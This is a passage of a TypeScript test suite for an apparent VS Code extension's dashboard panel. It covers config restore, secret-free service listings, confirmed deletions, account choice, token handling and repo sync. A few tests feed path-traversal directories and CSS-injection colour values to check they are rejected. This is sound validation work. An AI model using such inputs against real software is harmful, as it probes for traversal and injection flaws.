  const ws = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cs-snap-panel-')));
  fs.mkdirSync(path.join(ws, '.claudestrator'));
  const file = path.join(ws, '.claudestrator', 'config.yaml');
  fs.writeFileSync(file, 'baseBranch: main\n');
  const cfg = require('../../core/src/config') as typeof import('../../core/src/config');
  await cfg.editProjectConfig(ws, (doc) => doc.setIn(['baseBranch'], 'develop'));
  const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, { orch: { root: ws } });
  const [snap] = (await p.rpc.$configSnapshots()).project;
  assert.ok(snap);
  const asked: string[] = [];
  let answer: string | undefined = undefined; // dismissed, as Esc leaves it
  vscodeStub.window.showWarningMessage = async (text: string) => (asked.push(text), answer);
  assert.deepEqual(await p.rpc.$restoreConfigSnapshot({ scope: 'project', name: snap.name }), { restored: false });
  assert.match(asked[0]!, /^Put this project's config\.yaml back as it was on /);
  assert.equal(fs.readFileSync(file, 'utf8'), 'baseBranch: develop\n', 'not without your yes');
  answer = 'Restore';
  assert.deepEqual(await p.rpc.$restoreConfigSnapshot({ scope: 'project', name: snap.name }), { restored: true });
  assert.equal(fs.readFileSync(file, 'utf8'), 'baseBranch: main\n');
  assert.equal((await p.rpc.$configSnapshots()).project.length, 2);
});

test('panel: the Repos page lists a repo’s services without their variables, and approves only what the engine found waiting', async () => {
  const ws = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cs-svc-panel-')));
  const service = { name: 'db', run: 'docker compose up', ready: { port: 5434 }, timeout: 120, env: { TEST_DATABASE_URL: 'postgres://u:secret@127.0.0.1:5434/t' }, inputs: [], from: 'project' };
  const waiting = [{ repo: 'api', name: 'db', run: 'docker compose up', inputs: [], reason: "the project's config names it", hash: 'h' }];
  const approved: string[] = [];
  const engine = {
    layout: { gates: path.join(ws, 'gates') },
    repoStatus: async () => [],
    serviceStatus: () => [{ repo: 'api', name: 'db', state: 'ready', users: ['T-1'], log: '/x' }],
    serviceWaits: new Map([['checks:api', waiting]]),
    approveServices: async (taskId: string) => void approved.push(taskId),
  };
  fs.writeFileSync(path.join(ws, 'map.md'), 'x'.repeat(41));
  const context = ['map.md', 'gone.md', '.'].map((f) => path.join(ws, f));
  const config = { repos: { api: { name: 'api', path: 'api', baseBranch: 'main', gates: [], services: [service] } }, context, baseBranch: 'main', repoSets: {} };
  const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, { orch: { root: ws, engine, config: async () => ({ ok: true, config }) } });
  const data = await p.rpc.$repos();
  const repo = data.repos[0]!;
  assert.deepEqual(repo.services, [{ name: 'db', run: 'docker compose up', from: 'project', state: 'ready' }]);
  assert.deepEqual(repo.servicesWaiting, waiting);
  assert.deepEqual(data.context.map((f) => [f.rel, f.exists, f.tokens]), [['map.md', true, 11], ['gone.md', false, undefined], ['', true, undefined]], 'what each context file costs an agent, where that can be told');
  assert.doesNotMatch(JSON.stringify(data), /secret/, 'a variable may hold a password: it stays with the host');
  await p.rpc.$approveServices({ taskId: 'checks:api' });
  assert.deepEqual(approved, ['checks:api']);
});

test('panel: the sidebar deletes a task and opens config.yaml without a dashboard', async () => {
  const { deleteTask, openConfig } = await import('../src/panel');
  const done: string[] = [];
  const engine = {
    svc: { state: async () => ({ source: { kind: 'text', text: 'x' }, gitMode: 'worktree', repos: [{ name: 'api' }] }), runsElsewhere: async () => null, dir: (id: string) => path.join('/state', 'tasks', id) },
    isRunning: () => true,
    stop: async () => void done.push('stop'),
    settled: async () => void done.push('settled'),
    cleanup: async () => (done.push('cleanup'), []),
    remove: async () => void done.push('remove'),
  } as unknown as Parameters<typeof deleteTask>[0]['engine'];
  let detail = '';
  vscodeStub.window.showWarningMessage = async (_m: string, o: { detail: string }) => void (detail = o.detail);
  assert.deepEqual(await deleteTask({ engine, taskId: 'T-1' }), { deleted: false }, 'nothing without your yes');
  assert.ok(detail.startsWith(`This removes ${path.join('/state', 'tasks', 'T-1')} `), 'the folder it removes, where the task really is');
  assert.deepEqual(done, []);
  vscodeStub.window.showWarningMessage = async () => 'Delete';
  assert.deepEqual(await deleteTask({ engine, taskId: 'T-1' }), { deleted: true });
  assert.deepEqual(done, ['stop', 'settled', 'cleanup', 'remove'], 'stopped and settled before its worktrees go');

  // A pull request's task has a worktree whatever the git mode.
  done.length = 0;
  Object.assign(engine.svc, { state: async () => ({ source: { kind: 'pr' }, gitMode: 'branch', repos: [{ name: 'api' }] }) });
  vscodeStub.window.showWarningMessage = async (_m: string, o: { detail: string }) => ((detail = o.detail), 'Delete');
  assert.deepEqual(await deleteTask({ engine, taskId: 'T-1' }), { deleted: true });
  assert.match(detail, /Its worktrees are removed too, if they have no uncommitted work/);
  assert.deepEqual(done, ['stop', 'settled', 'cleanup', 'remove']);

  // The phone asked in Telegram's dialog already: no modal on the computer.
  done.length = 0;
  vscodeStub.window.showWarningMessage = async () => assert.fail('no modal for the phone');
  assert.deepEqual(await deleteTask({ engine, taskId: 'T-1', confirm: async () => true }), { deleted: true });
  assert.deepEqual(done, ['stop', 'settled', 'cleanup', 'remove']);

  const ws = fs.mkdtempSync(path.join(os.tmpdir(), 'cs-open-config-'));
  const shown: string[] = [];
  vscodeStub.window.showTextDocument = async (uri: { fsPath: string }) => void shown.push(uri.fsPath);
  await openConfig(ws, 'project');
  assert.deepEqual(shown, [path.join(ws, '.claudestrator', 'config.yaml')]);
  assert.match(fs.readFileSync(shown[0]!, 'utf8'), /^# Claudestrator workspace config/);

  // A dashboard that shows the deleted task leaves it; one that shows another stays.
  const { p, posted } = panel();
  Object.assign(p, { viewing: 'T-2' });
  p.taskDeleted('T-1');
  Object.assign(p, { viewing: 'T-1' });
  p.taskDeleted('T-1');
  assert.deepEqual(posted, [{ type: 'navigate', route: { name: 'home' } }]);
});

test('panel: a page still loading starts on the last screen asked for, not the first', async () => {
  const { p, posted } = panel();
  Object.assign(p, { booted: false, initialRoute: { name: 'task', taskId: 'A' }, context: { extension: { packageJSON: { version: '1.0.0' } } } });
  p.navigate({ name: 'task', taskId: 'B' });
  assert.deepEqual(posted, [], 'nothing goes to a page that does not listen yet');
  assert.deepEqual((await p.rpc.$boot()).route, { name: 'task', taskId: 'B' });
  p.navigate({ name: 'task', taskId: 'C' });
  assert.deepEqual(posted, [{ type: 'navigate', route: { name: 'task', taskId: 'C' } }], 'a booted page is sent there');
});

test("panel: a deleted task's screen hears so, and goes home", async () => {
  const { p } = panel();
  const svc = { exists: async () => false };
  Object.assign(p, { orch: { engine: { svc } }, viewing: 'T-1' });
  await assert.rejects(() => p.rpc.$task({ taskId: 'T-1' }), (e: { code?: string }) => e.code === 'no_task');
});

/** A panel over an orchestrator with only what Settings and the tools' health read. */
function integrationsPanel(orch: Record<string, unknown>) {
  const base = {
    telegram: { settings: async () => ({ hasToken: false, bot: null, paired: null, code: null, state: null, app: null, tunnel: 'cloudflared', server: { host: '', url: '', port: 8787 } }) },
  };
  const credentials = { hasAtlassianToken: false, hasBitbucketToken: false, atlassianAuth: () => null, bitbucketAuth: () => null, ...(orch.credentials as object | undefined) };
  const accounts = { list: async () => [], current: async () => null, limits: async () => null, ...(orch.accounts as object | undefined) };
  const health = { current: null, awakeTool: null, defaults: null, ensureReady: async () => {}, ...(orch.health as object | undefined) };
  const mcp = { state: { servers: [], checking: false, checkedAt: null, error: null }, intakeServer: async () => null, ...(orch.mcp as object | undefined) };
  return Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, { orch: { ...base, root: '/ws', ...orch, credentials, mcp, health, accounts } });
}

test('panel: only an account the host found is chosen (a folder with settings.json runs hooks); none picks the default', async () => {
  const chosen: (string | null | undefined)[] = [];
  const listed = [{ dir: '/home/me/.claude', label: 'default' }, { dir: '/home/me/.claude-2', label: 'work' }];
  const p = integrationsPanel({ accounts: { list: async () => listed, set: async (d?: string | null) => void chosen.push(d), current: async () => 'account' } });
  assert.equal(await p.rpc.$setAccount({ dir: '/home/me/.claude-2' }), 'account');
  assert.equal(await p.rpc.$setAccount({ dir: '' }), 'account', 'the default');
  await p.rpc.$setAccount({ dir: null });
  await p.rpc.$setAccount({});
  for (const dir of ['/tmp/evil', '/home/me/.claude-3', '/home/me/.claude-2/', '/home/me/../me/.claude-2', '/home/me/.claude/..']) {
    await assert.rejects(() => p.rpc.$setAccount({ dir }), /not one of the Claude Code accounts/, dir);
  }
  assert.deepEqual(chosen, ['/home/me/.claude-2', '', null, undefined], 'nothing else was written');
});

test('panel: the start screen gets each account\'s limits, and is passed by where you had the account remembered', async () => {
  const listed = [{ dir: '/h/.claude', label: 'default' }, { dir: '/h/.claude-2', label: 'work' }];
  const p = integrationsPanel({ root: '/ws', accounts: { list: async () => listed, set: async () => undefined, limits: async (dir: string) => (dir === '/h/.claude' ? { at: 1 } : null) } });
  const stored = new Map<string, unknown>();
  Object.assign(p, { context: { globalState: { get: (k: string) => stored.get(k), update: async (k: string, v: unknown) => void stored.set(k, v) } } });
  const first = await p.rpc.$accounts();
  assert.deepEqual(first.limits, { '/h/.claude': { at: 1 } });
  assert.equal(first.kept, false);
  await p.rpc.$setAccount({ dir: '/h/.claude', keep: true });
  await p.rpc.$setAccount({ dir: '/h/.claude-2' });
  assert.equal((await p.rpc.$accounts()).kept, true, 'another account picked elsewhere leaves it');
  Object.assign((p as unknown as { orch: object }).orch, { root: '/other' });
  assert.equal((await p.rpc.$accounts()).kept, false, 'another workspace asks');
  await p.rpc.$setAccount({ dir: '/h/.claude', keep: false });
  assert.deepEqual([...stored.values()].filter(Boolean), []);
});

test('panel: Settings say whether Bitbucket has a token, from storage or the environment, without the token', async () => {
  settingValues.clear();
  const env = process.env.BITBUCKET_API_TOKEN;
  delete process.env.BITBUCKET_API_TOKEN;
  try {
    const none = (await integrationsPanel({}).rpc.$settings()) as SettingsData;
    assert.deepEqual(none.bitbucket, { email: '', hasToken: false, fromEnv: false, connected: false });

    settingValues.set('bitbucket.email', 'ci@acme.com');
    const saved = (await integrationsPanel({ credentials: { hasBitbucketToken: true, bitbucketAuth: () => ({ email: 'ci@acme.com', token: 'bb-secret' }) } }).rpc.$settings()) as SettingsData;
    assert.deepEqual(saved.bitbucket, { email: 'ci@acme.com', hasToken: true, fromEnv: false, connected: true });
    assert.ok(!JSON.stringify(saved).includes('bb-secret'), 'the page never gets the token');

    process.env.BITBUCKET_API_TOKEN = 'from-env';
    const fromEnv = (await integrationsPanel({ credentials: { bitbucketAuth: () => ({ email: 'ci@acme.com', token: 'from-env' }) } }).rpc.$settings()) as SettingsData;
    assert.deepEqual(fromEnv.bitbucket, { email: 'ci@acme.com', hasToken: false, fromEnv: true, connected: true });
  } finally {
    if (env === undefined) delete process.env.BITBUCKET_API_TOKEN;
    else process.env.BITBUCKET_API_TOKEN = env;
  }
});

test('panel: the MCP servers you hide are kept on this machine and left out of the overview\'s counts', async () => {
  const stored = new Map<string, unknown>();
  const servers = [
    { name: 'Atlassian', scope: 'user', state: 'connected' },
    { name: 'claude.ai Asana', scope: 'claude.ai', state: 'needs_auth' },
    { name: 'jenkins', scope: 'user', state: 'failed' },
  ];
  const checkedAt = new Date().toISOString();
  const p = integrationsPanel({ mcp: { state: { servers, checking: false, checkedAt, error: null }, view: () => ({ servers, checking: false, checkedAt, error: null }) }, health: { current: { claude: {}, git: {}, gh: {}, glab: {} } } });
  Object.assign(p, { context: { globalState: { get: (k: string) => stored.get(k), update: async (k: string, v: unknown) => void stored.set(k, v) } } });

  await p.rpc.$setMcpHidden({ name: 'jenkins', hidden: true });
  await p.rpc.$setMcpHidden({ name: 'claude.ai Asana', hidden: true });
  await p.rpc.$setMcpHidden({ name: 'jenkins', hidden: true });
  assert.deepEqual(p.mcpHidden(), ['claude.ai Asana', 'jenkins'], 'once each');
  assert.deepEqual((await p.rpc.$mcp({})).hidden, ['claude.ai Asana', 'jenkins'], 'the Integrations page lists them apart');

  await p.rpc.$setMcpHidden({ name: 'claude.ai Asana', hidden: false });
  assert.deepEqual(p.mcpHidden(), ['jenkins']);

  stored.set('claudestrator.mcpHidden', ['jenkins', 7, null]);
  assert.deepEqual(p.mcpHidden(), ['jenkins'], 'what storage holds is narrowed');
});

test('panel: a task started to keep the computer awake does so, and the choice can change or stop', async () => {
  const calls: unknown[][] = [];
  const setAwake = (...a: unknown[]) => void calls.push(['setAwake', ...a]);
  const engine = { start: async () => ({ taskId: 'T-1', created: true }), launch: () => {} };
  const p = integrationsPanel({ engine, setAwake, health: { current: { claude: { ok: true } } } });
  await p.rpc.$start({ text: 'fix it', awake: { minutes: 120 } });
  await p.rpc.$start({ text: 'and this' });
  await p.rpc.$setAwake({ taskId: 'T-1', awake: { minutes: null } });
  await p.rpc.$setAwake({ taskId: 'T-1', awake: null });
  assert.deepEqual(calls, [['setAwake', 'T-1', { minutes: 120 }], ['setAwake', 'T-1', { minutes: null }], ['setAwake', 'T-1', null]], 'a task started without it keeps nothing awake');
});

test('panel: reviews started from links run, but for one left be; without Claude Code you are asked once, before any starts', async () => {
  const launched: string[] = [];
  const engine = {
    start: async ({ text }: { text: string }) => (text.endsWith('/1') ? { taskId: 'r-1', created: true } : { taskId: 'r-2', created: false, skipped: 'reviewed' }),
    launch: (taskId: string) => void launched.push(taskId),
  };
  const params = { text: 'https://github.com/o/r/pull/1 https://github.com/o/r/pull/2', scenario: 'pr-check', once: true };
  const p = integrationsPanel({ engine, health: { current: { claude: { ok: true } } } });
  assert.deepEqual((await p.rpc.$startReviews(params)).map((r) => r.started?.taskId), ['r-1', 'r-2']);
  assert.deepEqual(launched, ['r-1']);

  const before = vscodeStub.window.showWarningMessage;
  let asked = 0;
  vscodeStub.window.showWarningMessage = async () => void asked++;
  try {
    const without = integrationsPanel({ engine, health: { current: { claude: { ok: false, error: 'Claude Code CLI was not found' } } } });
    await assert.rejects(without.rpc.$startReviews(params), /was not found/);
  } finally {
    vscodeStub.window.showWarningMessage = before;
  }
  assert.equal(asked, 1);
  assert.deepEqual(launched, ['r-1']);
});

test("panel: a skill goes into the account's skills folder or the project's, and leaves it once you confirm", async () => {
  const account = fs.mkdtempSync(path.join(os.tmpdir(), 'cs-skill-acc-'));
  const ws = fs.mkdtempSync(path.join(os.tmpdir(), 'cs-skill-ws-'));
  const p = integrationsPanel({ root: ws, accounts: { choice: () => ({ dir: account }) } });
  const states = async () => (await p.rpc.$skills()).filter((k) => k.name === 'claudestrator-library').map((k) => [k.user.state, k.project?.state]);
  assert.deepEqual(await states(), [['absent', 'absent']]);

  await p.rpc.$addSkill({ name: 'claudestrator-library', scope: 'user' });
  await p.rpc.$addSkill({ name: 'claudestrator-library', scope: 'project' });
  assert.ok(fs.existsSync(path.join(account, 'skills', 'claudestrator-library', 'SKILL.md')), 'the account the agents use, ~/.claude by default');
  assert.ok(fs.existsSync(path.join(ws, '.claude', 'skills', 'claudestrator-library', 'SKILL.md')));
  assert.deepEqual(await states(), [['current', 'current']]);

  // The dialog's answers, in turn: dismissed, then Remove.
  const answers: (string | undefined)[] = [undefined, 'Remove'];
  vscodeStub.window.showWarningMessage = async () => answers.shift();
  assert.deepEqual(await p.rpc.$removeSkill({ name: 'claudestrator-library', scope: 'project' }), { removed: false }, 'not without your yes');
  assert.deepEqual(await p.rpc.$removeSkill({ name: 'claudestrator-library', scope: 'project' }), { removed: true });
  assert.deepEqual(await states(), [['current', 'absent']]);
  delete vscodeStub.window.showWarningMessage;
});

test("panel: the overview counts only the MCP servers you did not hide, and says what keeps the computer awake", async () => {
  const stored = new Map<string, unknown>([['claudestrator.mcpHidden', ['claude.ai Asana']]]);
  const servers = [
    { name: 'Atlassian', scope: 'user', state: 'connected' },
    { name: 'claude.ai Asana', scope: 'claude.ai', state: 'needs_auth' },
    { name: 'jenkins', scope: 'user', state: 'failed' },
  ];
  const awakeTool = { name: 'caffeinate', path: '/usr/bin/caffeinate', install: null, about: 'caffeinate, built into macOS' };
  const p = integrationsPanel({ root: '', engine: null, cards: async () => [], mcp: { state: { servers, checking: false, checkedAt: null, error: null } }, health: { awakeTool }, hasProjectConfig: async () => false, pendingPermissions: () => [] });
  Object.assign(p, { context: { globalState: { get: (k: string) => stored.get(k), update: async (k: string, v: unknown) => void stored.set(k, v) } } });
  const o = await p.rpc.$overview();
  assert.deepEqual(o.mcp, { total: 2, connected: 1, problems: 1, installed: 0, checking: false }, 'the rail warns of jenkins only');
  assert.deepEqual(o.awake, awakeTool);
  await p.rpc.$setMcpHidden({ name: 'jenkins', hidden: true });
  assert.deepEqual((await p.rpc.$overview()).mcp, { total: 1, connected: 1, problems: 0, installed: 0, checking: false }, 'nothing to warn of');
});

test("panel: the page's colours come with the overview and Settings as set, the defaults for what is none; changed from the page without a question", async () => {
  const { p, asked } = confirmingPanel({ gates: {}, answer: undefined });
  const shown = integrationsPanel({ root: '', engine: null, cards: async () => [], mcp: { state: { servers: [], checking: false, checkedAt: null, error: null } }, health: { awakeTool: null }, hasProjectConfig: async () => false, pendingPermissions: () => [] });
  Object.assign(shown, { context: { globalState: { get: () => undefined, update: async () => undefined } } });
  const look = async () => {
    const [o, s] = [await shown.rpc.$overview(), (await integrationsPanel({}).rpc.$settings()) as SettingsData];
    const of = (x: { colors: string; themeColor: string; buttonColor: string }) => [x.colors, x.themeColor, x.buttonColor];
    assert.deepEqual(of(o), of(s), 'both say the same');
    return of(o);
  };
  const keys = ['colors', 'themeColor', 'buttonColor'];
  try {
    for (const k of keys) settingValues.delete(k);
    assert.deepEqual(await look(), ['plum', '#49629c', '']);
    for (const [key, value] of [['colors', 'slate'], ['themeColor', '#143ca0'], ['buttonColor', '']]) await p.rpc.$updateSetting({ key: key!, value });
    assert.deepEqual(await look(), ['slate', '#143ca0', '']);
    for (const [key, value] of [['colors', 'violet'], ['themeColor', ''], ['buttonColor', 'red; x']]) await assert.rejects(p.rpc.$updateSetting({ key: key!, value }), /invalid setting/, key);
    assert.deepEqual(await look(), ['slate', '#143ca0', ''], 'nothing of those was written');
    assert.equal(asked.length, 0, 'a colour lets nobody do anything');
    // Written by hand into settings.json.
    for (const k of keys) settingValues.set(k, 'url(https://x)');
    assert.deepEqual(await look(), ['plum', '#49629c', '']);
  } finally {
    for (const k of keys) settingValues.delete(k);
  }
});

test("panel: which way a task's steps go comes with the overview as set, across for what is none", async () => {
  const { p } = confirmingPanel({ gates: {}, answer: undefined });
  const shown = integrationsPanel({ root: '', engine: null, cards: async () => [], mcp: { state: { servers: [], checking: false, checkedAt: null, error: null } }, health: { awakeTool: null }, hasProjectConfig: async () => false, pendingPermissions: () => [] });
  Object.assign(shown, { context: { globalState: { get: () => undefined, update: async () => undefined } } });
  const way = async () => (await shown.rpc.$overview()).taskWay;
  try {
    settingValues.delete('taskWay');
    assert.equal(await way(), 'across');
    await p.rpc.$updateSetting({ key: 'taskWay', value: 'down' });
    assert.equal(await way(), 'down');
    await assert.rejects(p.rpc.$updateSetting({ key: 'taskWay', value: 'up' }), /invalid setting/);
    settingValues.set('taskWay', 'up');
    assert.equal(await way(), 'across');
  } finally {
    settingValues.delete('taskWay');
  }
});

test('panel: Check again and Install… reach the orchestrator', async () => {
  const done: string[] = [];
  const tool = { name: 'systemd-inhibit', path: '/usr/bin/systemd-inhibit', install: null, about: 'systemd-inhibit, part of systemd' };
  const p = integrationsPanel({ health: { checkAwake: async () => (done.push('check'), tool), installAwake: () => void done.push('install') } });
  assert.deepEqual(await p.rpc.$checkAwake(), tool);
  await p.rpc.$installAwake();
  assert.deepEqual(done, ['check', 'install']);
});

test("panel: Open shows a skill's SKILL.md beside the dashboard, once it is added", async () => {
  const account = fs.mkdtempSync(path.join(os.tmpdir(), 'cs-skill-open-'));
  const p = integrationsPanel({ root: '', accounts: { choice: () => ({ dir: account }) } });
  const shown: unknown[] = [];
  vscodeStub.window.showTextDocument = async (uri: { fsPath: string }, opts: unknown) => void shown.push([uri.fsPath, opts]);
  try {
    await assert.rejects(p.rpc.$openSkill({ name: 'claudestrator-config', scope: 'user' }), /not added there/);
    await assert.rejects(p.rpc.$openSkill({ name: 'claudestrator-config', scope: 'project' }), /Open a folder/, 'no project without a folder');
    await p.rpc.$addSkill({ name: 'claudestrator-config', scope: 'user' });
    await p.rpc.$openSkill({ name: 'claudestrator-config', scope: 'user' });
    assert.deepEqual(shown, [[path.join(account, 'skills', 'claudestrator-config', 'SKILL.md'), { viewColumn: -2 }]]);
  } finally {
    delete vscodeStub.window.showTextDocument;
  }
});

test('panel: Bitbucket is saved trimmed, and tested only once it can be', async () => {
  const saves: unknown[] = [];
  const p = integrationsPanel({ credentials: { saveBitbucket: async (x: unknown) => void saves.push(x), bitbucket: () => null } });
  await p.rpc.$saveBitbucket({ email: '  ci@acme.com ', token: 'tok' });
  await p.rpc.$saveBitbucket({ email: 'ci@acme.com' });
  assert.deepEqual(saves, [{ email: 'ci@acme.com', token: 'tok' }, { email: 'ci@acme.com', token: undefined }], 'no token given: the saved one stays');
  await assert.rejects(p.rpc.$testBitbucket(), /Fill in the email and API token first/);

  const fetch = (async () => new Response(JSON.stringify({ display_name: 'CI Bot' }), { status: 200 })) as unknown as typeof globalThis.fetch;
  const ready = integrationsPanel({ credentials: { bitbucket: () => new BitbucketClient({ email: 'ci@acme.com', token: 'tok-123456789' }, { fetch }) } });
  assert.deepEqual(await ready.rpc.$testBitbucket(), { name: 'CI Bot', email: 'ci@acme.com' });
});

test("panel: the tools' health has GitLab's CLI and the Linear MCP server, next to GitHub's and Atlassian's", async () => {
  const cli = (ok: boolean, extra: Record<string, unknown> = {}) => ({ ok, path: ok ? '/usr/bin/x' : null, version: ok ? '1.0' : undefined, account: ok ? 'ann' : undefined, error: ok ? undefined : 'not installed (needed only for GitLab)', ...extra });
  const health = { checkedAt: 'now', claude: { ok: true }, git: { ok: true, version: '2' }, gh: cli(true), glab: cli(false) };
  const p = integrationsPanel({ health: { current: health }, mcp: { intakeServer: async (t: string) => (t === 'linear' ? { server: 'linear' } : { server: 'Atlassian', site: 'acme.atlassian.net' }) } });
  const h = (await p.healthSummary()) as HealthReport;
  assert.deepEqual(h.glab, { ok: false, version: undefined, account: undefined, error: 'not installed (needed only for GitLab)', installed: false });
  assert.deepEqual(h.gh, { ok: true, version: '1.0', account: 'ann', error: undefined, installed: true });
  assert.equal(h.linearMcp, 'linear');
  assert.equal(h.atlassianMcp, 'Atlassian');
});

test('panel: Sync pulls the configured repos named, with the tasks still running their branches kept, and deletes only what it found', async () => {
  const sync = require('../../core/src/sync') as { syncRepo: unknown; deleteMerged: unknown };
  const real = { syncRepo: sync.syncRepo, deleteMerged: sync.deleteMerged };
  const ws = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cs-sync-ws-')));
  const asked: { repo: string; dir: string; unfinished: boolean[] }[] = [];
  const branch = (scope: 'local' | 'origin', name: string) => ({ id: `api:${scope}:${name}`, repo: 'api', scope, branch: name });
  sync.syncRepo = async ({ repo, dir }: { repo: string; dir: string }, opts: { taskUnfinished(id: string): Promise<boolean> }) => {
    asked.push({ repo, dir, unfinished: await Promise.all(['T-run', 'T-stopped', 'T-done', 'T-gone'].map((id) => opts.taskUnfinished(id))) });
    return { repo, dir, base: 'main', pull: { kind: 'up-to-date', branch: 'main' }, merged: [branch('local', 'a'), branch('origin', 'a')], kept: [] };
  };
  const deleted: { dir: string; ids: string[] }[] = [];
  sync.deleteMerged = async ({ dir, branches }: { dir: string; branches: { id: string }[] }) => (deleted.push({ dir, ids: branches.map((b) => b.id) }), branches.map((b, i) => ({ id: b.id, ok: i === 0, ...(i > 0 && { note: 'refused' }) })));
  const states: Record<string, string> = { 'T-run': 'active', 'T-stopped': 'stopped', 'T-done': 'done' };
  const engine = { svc: { state: async (id: string) => (states[id] ? { status: states[id] } : Promise.reject(new Error('no task'))) } };
  const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, {
    orch: { engine, root: ws, config: async () => ({ ok: true, config: { repos: { api: { name: 'api', path: 'services/api' } } } }) },
  });
  try {
    await assert.rejects(() => p.rpc.$syncRepos({ repos: ['api', 'web'] }), /web is not configured here/);
    const run = await p.rpc.$syncRepos({ repos: ['api'] });
    assert.deepEqual(asked, [{ repo: 'api', dir: path.join(ws, 'services', 'api'), unfinished: [true, true, false, false] }], 'a running or stopped task keeps its branch; a finished or deleted one does not');

    // Only what this run found: an id the page made up is not deleted.
    const out = await p.rpc.$syncDelete({ runId: run.runId, ids: ['api:local:a', 'api:origin:a', 'api:local:main'] });
    assert.deepEqual(deleted, [{ dir: path.join(ws, 'services', 'api'), ids: ['api:local:a', 'api:origin:a'] }]);
    assert.deepEqual(out.map((d) => d.ok), [true, false]);
    assert.deepEqual(p.syncRun!.repos[0]!.merged.map((b) => b.id), ['api:origin:a'], 'what is gone is not offered again');
    await assert.rejects(() => p.rpc.$syncDelete({ runId: 'another', ids: ['api:origin:a'] }), /no longer the last one/);
  } finally {
    Object.assign(sync, real);
  }
});

test('panel: Resolve with Claude opens Claude Code in the repo whose merge stopped, with its conflicts as the first message', async (ctx) => {
  const opened: Record<string, unknown>[] = [];
  vscodeStub.window.createTerminal = (options: Record<string, unknown>) => (opened.push(options), { show() {} });
  const accountChoice = () => ({ dir: '/home/me/.claude-work' });
  const t = terminalsFor(accountChoice);
  ctx.after(t.close);
  const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, {
    orch: { health: { claudeCommand: () => '/opt/bin/claude' }, ...t },
    syncRun: {
      runId: 'r1',
      repos: [
        { repo: 'api', dir: '/ws/api', base: 'main', pull: { kind: 'conflict', branch: 'feat/x', base: 'main', files: ['app.js', 'lib/b.js'] }, merged: [], kept: [] },
        { repo: 'web', dir: '/ws/web', base: 'main', pull: { kind: 'up-to-date', branch: 'main' }, merged: [], kept: [] },
      ],
    },
  });
  await p.rpc.$syncResolve({ runId: 'r1', repo: 'api' });
  const [o] = opened;
  assert.equal(o!.name, 'Merge · api');
  assert.equal(o!.shellPath, '/opt/bin/claude', 'Claude itself, no shell');
  assert.equal(o!.cwd, '/ws/api');
  assert.equal((o!.env as { CLAUDE_CONFIG_DIR?: string }).CLAUDE_CONFIG_DIR, '/home/me/.claude-work');
  assert.match((o!.shellArgs as string[])[0]!, /merging origin\/main into the branch feat\/x stopped on conflicts in:\n- app\.js\n- lib\/b\.js/);
  stateHooks(o!.shellArgs as string[], o!.env);
  await assert.rejects(() => p.rpc.$syncResolve({ runId: 'r1', repo: 'web' }), /web has no merge waiting on conflicts/);
  await assert.rejects(() => p.rpc.$syncResolve({ runId: 'r0', repo: 'api' }), /no longer the last one/);
  assert.equal(opened.length, 1);
});

test("panel: a task of another machine is answered there; an answer that sends something out is asked about first", async () => {
  const answered: unknown[] = [];
  const view = { name: 'box', state: 'connected', error: null, retryAt: null, tasks: [{ taskId: 'T-2', title: 'Rate limits', status: 'Confirm push', state: 'waiting', updatedAt: '', checkpoint: { id: 'confirm-push', options: ['push', 'local'], text: 'api: 2 commits', at: 'A' } }] };
  const machines = { list: () => [view], answer: async (a: unknown) => void answered.push(a), stop: async () => {}, resume: async () => {} };
  const p = integrationsPanel({ machines });
  const asked: string[] = [];
  let answer: string | undefined;
  vscodeStub.window.showWarningMessage = async (text: string) => (asked.push(text), answer);
  try {
    await assert.rejects(p.rpc.$machineAnswer({ machine: 'box', taskId: 'T-2', option: 'push' }), /cancelled/);
    assert.deepEqual([asked, answered], [['push on box: T-2 sends this out.'], []], 'not sent without your yes');
    answer = 'Send';
    await p.rpc.$machineAnswer({ machine: 'box', taskId: 'T-2', option: 'push' });
    await p.rpc.$machineAnswer({ machine: 'box', taskId: 'T-2', option: 'local' });
    assert.deepEqual(answered, [{ machine: 'box', taskId: 'T-2', option: 'push', at: 'A', confirmed: true }, { machine: 'box', taskId: 'T-2', option: 'local' }]);
    assert.equal(asked.length, 2, 'keeping it local asks nothing');
    view.tasks[0]!.checkpoint = { id: 'protected-changes', options: ['apply', 'skip'], text: 'api: .mcp.json', at: 'B' };
    answer = 'Apply';
    await p.rpc.$machineAnswer({ machine: 'box', taskId: 'T-2', option: 'apply' });
    assert.equal(asked.at(-1), "apply on box: T-2 writes an agent's changes into the repos' settings there.");
    assert.deepEqual(answered.at(-1), { machine: 'box', taskId: 'T-2', option: 'apply', at: 'B', confirmed: true });
    await assert.rejects(integrationsPanel({ machines: null }).rpc.$machineStop({ machine: 'box', taskId: 'T-2' }), /reaches no other machine/);
  } finally {
    delete vscodeStub.window.showWarningMessage;
  }
});

test('panel: handing a task to a machine needs machines, a machine that is configured, and your yes; without it nothing is sent', async () => {
  await assert.rejects(integrationsPanel({ machines: null }).rpc.$handoffTask({ machine: 'box', taskId: 'T-2' }), /reaches no other machine/);

  const machines = { config: (name: string) => { if (name !== 'box') throw new Error(`no machine named ${name}`); return { name: 'box', ssh: 'box', workspace: '/srv/app', cli: '/bin/true' }; }, ssh: { run: async () => { throw new Error('ssh must not be reached'); } } };
  const p = integrationsPanel({ machines });
  await assert.rejects(p.rpc.$handoffTask({ machine: 'nowhere', taskId: 'T-2' }), /no machine named nowhere/);

  const asked: { text: string; detail: string }[] = [];
  vscodeStub.window.showWarningMessage = async (text: string, o: { detail: string }) => (asked.push({ text, detail: o.detail }), undefined);
  try {
    await assert.rejects(p.rpc.$handoffTask({ machine: 'box', taskId: 'T-2' }), /cancelled/);
    assert.equal(asked.length, 1);
    assert.equal(asked[0]!.text, 'Hand T-2 to box?');
    assert.match(asked[0]!.detail, /can no longer be run from this machine/);
  } finally {
    delete vscodeStub.window.showWarningMessage;
  }
});

test("panel: an answer from the page reaches the engine as the person's own, so a push is not refused there", async () => {
  const calls: unknown[] = [];
